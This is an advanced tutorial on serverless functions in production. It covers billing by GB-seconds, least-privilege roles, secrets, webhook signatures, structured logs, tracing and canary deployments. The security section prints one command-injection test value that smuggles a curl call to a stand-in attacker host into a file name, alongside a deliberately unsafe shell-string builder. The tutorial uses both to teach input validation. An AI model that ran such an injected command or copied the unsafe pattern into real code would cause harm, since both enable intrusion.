---
title: Functions in production
level: advanced
---

## Memory, time and what a function costs
Two teams run the same function. One pays four times as much as the other, and its users wait longer. The difference is one setting that nobody has looked at since the first day: memory.

### How the bill is made

The usual formula has two parts: a small amount per **call**, and an amount for **memory times duration**. The unit is the **gigabyte-second** (GB-s): one gigabyte for one second.

```python
def gb_seconds(calls, memory_mb, milliseconds):
    return calls * (memory_mb / 1024) * (milliseconds / 1000)


print(round(gb_seconds(1_000_000, 512, 800)))
print(round(gb_seconds(1_000_000, 1024, 400)))
print(round(gb_seconds(1_000_000, 1024, 800)))
```

Output:
```text
400000
400000
800000
```

You pay for the memory that you **configured**, not for what you used. And you pay for the whole duration, also when your code only waits for a database.

### Memory is also processor

On Lambda and similar platforms, processor power grows with memory. A function with 512 MB has a part of a processor. With twice the memory, computing takes about half the time. So lines one and two cost the same, and in line two the user waits half as long.

This is true only for **computing**. If the function waits 800 milliseconds for a database, more memory changes nothing, and line three shows the result: double cost, same wait.

The right value is found by measuring. Run the function with realistic events at 256, 512, 1024 and 2048 MB, and compare cost and time:

```python
measured = {256: 3200, 512: 1500, 1024: 740, 2048: 690}

best = None
for memory, ms in measured.items():
    units = round(memory / 1024 * ms)
    print(f"{memory:5} MB {ms:5} ms {units:5} units")
    if best is None or units < best[1]:
        best = (memory, units)
print("lowest cost:", best[0], "MB")
```

Output:
```text
  256 MB  3200 ms   800 units
  512 MB  1500 ms   750 units
 1024 MB   740 ms   740 units
 2048 MB   690 ms  1380 units
lowest cost: 1024 MB
```

At 2048 MB, the second processor core is not used by this program, so the time hardly falls. There are open tools that make this series automatically. Repeat it after large changes.

Too little memory is dangerous in another way: when the function needs more than it has, it is killed without a clean error.

### Where the rest of the money goes

In many systems, the function is a small part of the bill. Look at the whole path of one event:

- The **gateway**, which charges per request, often more than the function itself.
- **Logs**: a function that writes its whole event can cost more for logs than for computing.
- **Network**: a NAT gateway, needed by functions in a private network for the internet, costs money per hour and per gigabyte.
- **Queues, workflow steps, database requests.** A workflow with 40 small steps for each of a million orders is 40 million steps.
- **Warm instances**, which cost money all the time.

### Waiting is the enemy

You pay while your code waits. So:

- Make independent calls **at the same time** and not one after another. Three calls of 200 milliseconds then take 200 and not 600.

```python
import asyncio


async def fetch(name, seconds):
    await asyncio.sleep(seconds)
    return name


async def main():
    clock = asyncio.get_running_loop().time
    start = clock()
    names = await asyncio.gather(
        fetch("price", 0.2), fetch("stock", 0.2), fetch("rating", 0.2)
    )
    print(names, "under 0.5 s:", clock() - start < 0.5)


asyncio.run(main())
```

Output:
```text
['price', 'stock', 'rating'] under 0.5 s: True
```

- Do not wait for other functions. Use a workflow or a queue.
- Filter events before the call, and take messages in batches.
- Leave out the function altogether if a service can do the step: a gateway can write directly to a queue, and a workflow can read a table.

### When a container is cheaper

A function is billed per use, and a container per hour, used or not. So the question is how busy the container would be. A rough way to decide:

1. Calculate the average concurrency: calls per second times duration.
2. If it is far below one, functions win clearly.
3. If it is constantly several at once, day and night, calculate both with the current price lists.
4. Add the work of people: updates, scaling rules, on-call duty.

Platforms on which one instance handles many requests at once, such as Cloud Run, move this border. When requests mostly wait, twenty can share one instance and its cost.

Do not guess. Take real numbers from a month, and calculate again when the load has changed a lot.

### Protection against surprises

A loop or an attack can start millions of calls. Set a **maximum** of instances for each function, limits per client in the gateway, and a budget alert with a forecast. The alert comes hours late, so the limits are the real protection.

### Exercise

A function with 1024 MB runs 2 million times per month, 900 milliseconds each. Of these, 700 are three database calls one after another, which do not depend on each other. What do you change first, and what is the effect in GB-seconds? Assume that the three calls take 300, 200 and 200 milliseconds.

### Solution

Today: 2,000,000 times 1 GB times 0.9 s are 1,800,000 GB-s. Make the three calls at the same time: they then take as long as the slowest, 300 ms. The function runs for 200 + 300 = 500 ms, which is 1,000,000 GB-s, 44 percent less, and users wait 400 ms less.

After that, look at memory: 60 percent of the time is now waiting. Measure 512 MB. The 200 ms of computing may become 400, so 700 ms at half a gigabyte are 700,000 GB-s. That is cheaper but slower. Whether you want it depends on whether somebody waits.

### Key points

- Cost is calls plus configured memory times duration.
- More memory brings more processor and can cost the same with half the wait.
- You pay for waiting, so make independent calls at the same time.
- Look at gateway, logs and network as well as at the function.

### Questions

Question: You double the memory of a function, and the cost stays the same. How is this possible?
Answer: The processor grows with memory. If the function mostly computes, it finishes in about half the time, so memory times duration is unchanged and users wait less. If it mostly waits for other systems, the time stays and the cost doubles.

Question: How do you find the right memory setting?
Answer: I measure the function with realistic events at several sizes and compare duration and GB-seconds. For work where a user waits, I may take a size above the cheapest. I also look at the highest memory use, so that there is a reserve, and I repeat it after large changes.

Question: Your serverless bill doubled, but the number of function calls is equal. What do you check?
Answer: The duration first, because a slower database makes each call longer. Then the other parts: log volume, data through a NAT gateway, workflow steps, database requests and warm instances. The bill by service shows which line grew.

Question: When would you move a function to a container?
Answer: When its concurrency is high and steady over the whole day, so that a container would be well used, or when it needs long runs, much memory or lasting connections. I compare both with real numbers and include the work of operation. Clean separation of logic and handler makes the move small.

## Permissions, secrets, input and networks
There is no server that you must patch. Some teams conclude that security is done. In fact, the danger moves: to permissions that are too wide, to input that nobody checks, to libraries with holes, and to secrets in settings.

### Small rights for each function

Each function has an identity, and that identity has rights. If an attacker takes over the function, they can do exactly what the function can do.

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject"],
      "Resource": "arn:aws:s3:::shop-uploads/receipts/*"
    },
    {
      "Effect": "Allow",
      "Action": ["dynamodb:PutItem"],
      "Resource": "arn:aws:dynamodb:eu-west-1:111122223333:table/receipts"
    }
  ]
}
```

This function may read one part of one bucket and write to one table. It cannot delete, list or read other tables. Compare that with `"Action": "*"`, which is written so quickly in the first week and stays for years.

- One identity **per function**, not one for all.
- No star in the resource, if you can name it.
- The person or pipeline who deploys has other rights than the function.

Also look at the other direction: who may start the function? If a bucket may start it, name the bucket **and** the account, since a bucket name could belong to somebody else one day.

### Every event is input

People check web requests and forget the others. A file name, a message, the text of a mail: all of it can come from an attacker.

```python
import re


def unsafe(name):
    return f"convert '{name}' small.png"


def safe(name):
    if not re.fullmatch(r"[A-Za-z0-9_-]{1,64}\.png", name):
        raise ValueError("bad file name")
    return ["convert", name, "small.png"]


evil = "a.png'; curl evil.example.com; '"
print(unsafe(evil))
print(safe("holiday.png"))
try:
    safe(evil)
except ValueError as error:
    print(error)
```

Output:
```text
convert 'a.png'; curl evil.example.com; '' small.png
['convert', 'holiday.png', 'small.png']
bad file name
```

The first version, given to a shell, would run three commands, and one of them talks to the attacker. The second allows only known characters and passes a **list**, so that no shell takes part. The same holds for SQL: use parameters, never text that you put together. And check the **size** of everything before you load it.

### Secrets

Where does a password belong?

| Place | Judgment |
|---|---|
| In the code | never |
| In an environment variable as plain text | visible to all who may see the settings; avoid |
| In a secret store, read at the start | good |
| Not needed, because the function's identity signs in | best |

Read the secret once per instance, and keep it for some minutes:

```python
import time


class Cached:
    def __init__(self, load, seconds, clock=time.monotonic):
        self.load, self.seconds, self.clock = load, seconds, clock
        self.value, self.until = None, float("-inf")

    def get(self):
        if self.clock() >= self.until:
            self.value = self.load()
            self.until = self.clock() + self.seconds
        return self.value


moments = iter([0, 0, 100, 400, 400])
versions = iter(["old", "new"])
secret = Cached(lambda: next(versions), 300, clock=lambda: next(moments))
print(secret.get(), secret.get(), secret.get())
```

Output:
```text
old old new
```

Without the end time, a running instance would keep the old password after a change, perhaps for hours. If the target refuses the password, load it again at once and try one more time.

Write no secrets, tokens or personal data to the log. The line `print(event)` is the most frequent leak, since a web event contains the `Authorization` header.

### Libraries

Your ten lines bring forty packages, and one of them can be harmful or old. Fix versions with a lock file, let a tool check for known holes, update regularly, and remove what you do not use. Also watch the **runtime** version. Platforms announce the end of old language versions, and then you must move.

### Networks

By default, functions run in a network of the provider and can reach the internet. For a private database, you connect them to your own network. On Lambda, the function then has **no** way to the internet, unless you add a NAT gateway, or private endpoints for the cloud's own services. "Since we connected it to the network, it hangs" has this reason nearly always.

A private network is not needed for security in itself. A function without it has no open port either. Use it when a target demands it, or when you must control what goes out.

### Public functions

An open function address without a check is a gift: anyone can call it as often as they like, and you pay. For a **webhook**, so a call from a partner, check the **signature**:

```python
import hashlib
import hmac


def valid(secret, timestamp, body, signature, now, tolerance=300):
    if abs(now - timestamp) > tolerance:
        return False
    text = f"{timestamp}.{body}".encode()
    good = hmac.new(secret, text, hashlib.sha256).hexdigest()
    return hmac.compare_digest(good, signature)


key, body = b"demo-secret", '{"paid": true}'
sent = hmac.new(key, f"1000.{body}".encode(), hashlib.sha256).hexdigest()
print(valid(key, 1000, body, sent, now=1010))
print(valid(key, 1000, '{"paid": false}', sent, now=1010))
print(valid(key, 1000, body, sent, now=9000))
```

Output:
```text
True
False
False
```

The time is part of the signed text, so an old call cannot be repeated later. `compare_digest` takes the same time for each wrong value and gives no hints. Check the signature over the **raw** body, before you parse it.

### Exercise

A function has the environment variable `DB_PASSWORD`, the right `s3:*` on all buckets, prints each event, and uses the file name of the event in an SQL text. Order the four faults by danger, and repair each.

### Solution

1. **SQL from the file name.** Anyone who can upload can change the database. Use parameters.
2. **`s3:*` on everything.** Together with the first hole, all company files are in danger. Allow `s3:GetObject` on one prefix.
3. **Printing each event.** Personal data and perhaps tokens lie in the logs. Log chosen fields only, and delete the old entries.
4. **The password in the settings.** Move it to a secret store, or better, let the identity of the function sign in to the database. Then change the old password, because it has been seen.

One can argue about 3 and 4. It is important that you can say why.

### Key points

- One small identity per function limits what a break-in can do.
- Each event is input from outside, file names too.
- Keep secrets in a store with a short cache, or avoid them.
- Check signatures and time of webhooks, and limit calls of public functions.

### Questions

Question: Which security duties remain with you when you use functions?
Answer: The code, its libraries, the permissions of the function, the check of all input, secrets, and the settings of triggers and data. The provider takes care of machines, operating system and isolation. Most incidents come from wide permissions and unchecked input.

Question: Why should each function have its own role?
Answer: Then a hole in one function opens only what this function needs. With a common role, each function has the sum of all rights, and nobody dares to remove one. Separate roles also make the logs clear about who did what.

Question: After connecting a Lambda function to a VPC, calls to an outside API time out. Why?
Answer: Inside the VPC, the function has no public address, so an internet gateway does not help. It needs a private subnet with a route to a NAT gateway. For services of the same cloud, VPC endpoints are an alternative without going through the internet.

Question: How do you secure a webhook endpoint?
Answer: I check an HMAC signature over the raw body and a timestamp with a shared secret, compare it in constant time, and refuse old timestamps. Then I put the event on a queue and answer quickly. The event ID makes the handling idempotent, since partners send calls again.

## Logs, metrics, traces and finding faults
You cannot sign in to a function and look around. The instance is gone before you hear of the error. All you will ever know about a run is what it sent out while it lived. So you decide **in advance** what you will be able to find out.

### Logs that can be searched

Write one JSON object per line. Give each line the ID of the call, the version of the code, what happened, and the business ID.

```python
import json

COMMON = {"version": "1.4.2"}


def log(level, message, **fields):
    print(json.dumps({"level": level, "text": message, **COMMON, **fields}))


def handler(event, context):
    log("info", "start", call=context["id"], order=event["id"])
    if event["total"] < 0:
        log("error", "bad", call=context["id"], order=event["id"])
        return "rejected"
    return "ok"


print(handler({"id": "o7", "total": -1}, {"id": "r-1"}))
```

Output:
```text
{"level": "info", "text": "start", "version": "1.4.2", "call": "r-1", "order": "o7"}
{"level": "error", "text": "bad", "version": "1.4.2", "call": "r-1", "order": "o7"}
rejected
```

Now you can ask "all errors of version 1.4.2" or "everything about order o7". With free text, you cannot. Set how long logs are kept. Some platforms keep them forever by default, and you pay for it.

### One ID through all parts

An order passes a gateway, two functions, a queue and a workflow. Without a common ID, you have five separate stories. Create a **correlation ID** at the entrance, or take over the one that comes in, write it in each log line, and pass it on: as a header, or as an attribute of the message.

**Distributed tracing** does this in a standard way. Each step is a **span** with a start and an end, and all spans of a request form a **trace**. OpenTelemetry is the open standard. In a picture of a trace you see at once whether the time went into the start, the database or a partner. Queues break the chain unless you pass the trace ID in the message.

### The numbers to watch

| Number | Tells you |
|---|---|
| Errors, as a share of calls | is the work failing? |
| Duration, 95th and 99th percentile | how long do the slow ones take? |
| Throttled calls | has a limit been reached? |
| Concurrent instances | how near is the limit? |
| Age of the oldest message | does the worker keep up? |
| Dead-letter messages | is work lying around? |
| Cold starts | how many users are affected? |

Averages hide the pain. Look at the slow end:

```python
def percentile(values, share):
    ordered = sorted(values)
    index = max(0, -(-len(ordered) * share // 100) - 1)
    return ordered[index]


times = [90] * 95 + [2400] * 5
print(sum(times) / len(times), percentile(times, 50), percentile(times, 99))
```

Output:
```text
205.5 90 2400
```

The average says 205 milliseconds, which no user ever saw. Five of a hundred waited 2.4 seconds.

Set alarms on things that somebody must repair: error share, age of messages, dead letters, throttling. And on **silence**: a nightly function that did not run at all makes no error. Let it report "done", and alarm if this report is missing.

### Reading the signs

| Sign | Usual reason |
|---|---|
| No log at all | the trigger or its permission is missing, or a filter |
| "Task timed out after ..." | an outside call without a limit, no way out of the network, or too little memory |
| Killed, exit without a message | memory was used up |
| Error only at the first call of an instance | code outside the handler: missing setting, wrong package |
| "Access denied" | the role of the function; the message names action and resource |
| Works alone, fails under load | connections, limits, shared global data |
| Slow only sometimes | cold starts, or a slow partner |
| Works, but the client sees 502 | the answer has a wrong form |
| Same work twice | repeated delivery, visibility time too short |

### A method

1. Which function, which version, since when, what share of the calls?
2. What changed: a deployment, a setting, a limit, the data?
3. If it was a deployment, go back **now**.
4. Take **one** failed event and follow it by its ID through all parts.
5. Run this event against the code on your machine. Since handlers are ordinary functions, this takes a minute.
6. Repair, add the event as a test, send the failed events back from the dead-letter queue.

Step 5 works only if the event was kept. That is a further reason for a failure destination: it stores the event together with the error.

### Too many logs

Log everything at the error level, and details only for a share of the calls, for example for one of a hundred, or for one customer while you search. Never write the whole event as a habit.

### Exercise

A function that reads a queue works in tests. In production, at each peak about three percent of the calls end with "Task timed out after 10.00 seconds". The rest take 200 milliseconds. There is no other message. Give two likely reasons, and say how you tell them apart.

### Solution

A run that normally takes 200 milliseconds and sometimes reaches ten seconds is waiting for something that never answers. Reason one: it waits for a **database connection**, because the peak uses up all of them. Reason two: an **outside call** hangs now and then, without a time limit of its own.

To tell them apart, write a log line before and after each outside step with the duration, or look at the trace: the span without an end is the reason. Also compare the number of concurrent instances with the limit of the database at the time of the errors. In both cases, first give each call its own limit of two or three seconds. Then the next error names its reason itself. After that, set a maximum of instances for the first reason, or retries for the second.

### Key points

- Decide in advance what a run reports, because nothing remains of it.
- One ID goes through all parts, also through queues.
- Watch percentiles, age of messages, dead letters and silence.
- Keep failed events, so that you can run them on your machine.

### Questions

Question: How do you follow one request through several functions and queues?
Answer: With a correlation or trace ID that is created at the entrance, written in each log line and passed on in headers and message attributes. A tracing tool based on OpenTelemetry collects the spans and shows the path with the time of each step.

Question: What alarms do you set for a function that works on a queue?
Answer: The age of the oldest message, which shows whether it keeps up, any message in the dead-letter queue, the error share, and throttled calls. I also want an alarm if nothing was processed in a period in which there is always work.

Question: A function writes no logs at all, although events should arrive. What do you check?
Answer: Whether it was called at all: the metric for calls, the trigger and its filter, and the permission of the source to call it. If it was called, the function may lack the right to write logs. An error in the code would normally leave a trace.

Question: Why is the average duration a bad measure?
Answer: A few very slow calls disappear in the average among many fast ones, although these users suffer. The 95th or 99th percentile shows how long the slowest few percent take. For functions, these are often cold starts or a slow partner.

## Deploying: templates, versions and gradual release
Changing a function in the browser editor takes ten seconds. It is also the reason why nobody knows what is running, why the code in the repository differs, and why the way back is missing. In production, each change comes from a file, through a pipeline.

### Describe the whole system

A function alone is nothing. Its trigger, rights, queue, table and alarms belong together, so describe them in one place and create them together. There are several kinds of tools:

| Tool | Kind |
|---|---|
| SAM, Serverless Framework | short templates made for functions |
| Terraform, OpenTofu | general, for many providers |
| CDK, Pulumi | the infrastructure is written in a programming language |
| Bicep, CloudFormation | the provider's own language |

The best choice is usually the one that your company uses already. What counts is that every environment comes from the same files with other parameters.

Separate things by their **life**. Tables and buckets hold data and rarely change. Functions change daily. If both are in one unit, a mistake in a deployment can delete the table. Put data into its own unit, and protect it against deletion.

### Versions and aliases

On Lambda, `$LATEST` is the code that can still change. A **published version** never changes. An **alias** is a name, such as `live`, that points to a version. All triggers call the alias.

```yaml
Resources:
  Orders:
    Type: AWS::Serverless::Function
    Properties:
      Handler: app.handler
      Runtime: python3.13
      AutoPublishAlias: live
      DeploymentPreference:
        Type: Canary10Percent5Minutes
        Alarms: [!Ref OrdersErrors]
  OrdersErrors:
    Type: AWS::CloudWatch::Alarm
    Properties:
      Namespace: AWS/Lambda
      MetricName: Errors
      Dimensions:
        - { Name: FunctionName, Value: !Ref Orders }
        - { Name: Resource, Value: !Sub "${Orders}:live" }
      Statistic: Sum
      Period: 60
      EvaluationPeriods: 1
      Threshold: 5
      ComparisonOperator: GreaterThanThreshold
      TreatMissingData: notBreaching
```

Each deployment publishes a version. The alias first sends 10 percent of the calls to it. If the alarm rings within five minutes, the alias goes back to the old version by itself. Otherwise all calls move over. Cloud Run has **revisions** with shares of traffic, and Azure Functions has slots on some plans.

Going back must be **one step** that takes seconds and needs no new build. Practice it before you need it.

### A canary only helps if you can see something

Ten percent of ten calls per minute is one call. No alarm can judge that. For little traffic, use another way: deploy without traffic, run a set of real test calls against the new version, then switch.

For work from a queue, percentages work as well, but errors show later. Look at the dead letters and the results, not only at error counts.

### Old and new at the same time

During a release, and in the minutes after it, **both versions run**. Messages that the old version wrote are read by the new one, and the reverse. So changes in data formats need several steps:

```python
def read_order(message):
    if "amount_cents" in message:
        return message["amount_cents"]
    return round(message["amount"] * 100)


print(read_order({"amount": 18.4}), read_order({"amount_cents": 1840}))
```

Output:
```text
1840 1840
```

1. Release a reader that understands the **old and the new** form.
2. Release the sender that writes the new form.
3. When no old message can exist any more, not even in a dead-letter queue, remove the old way.

The same goes for tables: first add, then use, then remove. This way is called **expand and contract**.

### The pipeline

1. Check the code and run the local tests.
2. Build **once**. The package gets a version and is not built again.
3. Create a temporary environment, run a few tests through the real triggers, delete it.
4. Deploy to test, then to production with a gradual release.
5. Watch for a while, and report the result.

The pipeline signs in to the cloud with a short-lived token by federation, and not with a stored key. Its rights are limited to the parts that it deploys.

### Things that are often forgotten

- **Limits per environment.** A test account with its own quota cannot take instances away from production. Use separate accounts or projects.
- **Settings are changes too.** A wrong timeout can do as much harm as wrong code. They go through the same way.
- **Switches.** With a feature flag, you turn new behavior on for some users, without a new release, and off again at once. Remove old flags, or nobody understands the code in a year.
- **The runtime.** Plan the move to newer language versions each year, and test it as any other change.

### Exercise

The sender function now writes the field `customer_id` in place of `customerId`. Both functions were deployed at the same moment. For ten minutes, messages went to the dead-letter queue. Explain why, and what you do with these messages.

### Solution

The queue still had messages in the old form, and the new reader does not know `customerId`. In addition, both deployments never end in exactly the same second, so for a short time an old sender works with a new reader. Release a reader that accepts both names. Then send the messages back from the dead-letter queue. They work now, and because the handler is idempotent, nothing happens twice. Next time: first the reader for both forms, then the sender, and some weeks later remove the old name.

### Key points

- Function, trigger, rights and alarms come from one set of files.
- Triggers call an alias, so releasing and going back are changes of a pointer.
- Old and new versions run at the same time, so formats change in several steps.
- A canary needs enough traffic and an alarm that can judge it.

### Questions

Question: How do you release a new version of a function safely?
Answer: The pipeline publishes an unchangeable version and moves a small share of the calls to it through an alias. Alarms on errors and delay watch it, and the alias goes back by itself if they ring. With little traffic, I test the new version directly before I switch.

Question: Why should data stores and functions be in separate deployment units?
Answer: They have different lives. Functions change daily and can be created again at any time, while a table holds data that cannot. If a function's deployment fails or is removed, the table must not be touched. Deletion protection on the data is a second guard.

Question: Two functions exchange messages, and the format must change. What is the order of releases?
Answer: First the reader learns both formats, then the sender writes the new one, and after all old messages are gone, also from dead-letter queues, the reader drops the old format. Both versions run together during each step, so each must understand the other.

Question: What is wrong with editing a function in the web console?
Answer: The change is in no repository, was not reviewed or tested, and the next deployment overwrites it. There is no simple way back. In production, people should have only read rights, and an urgent repair goes through the same pipeline, which must be fast enough for that.
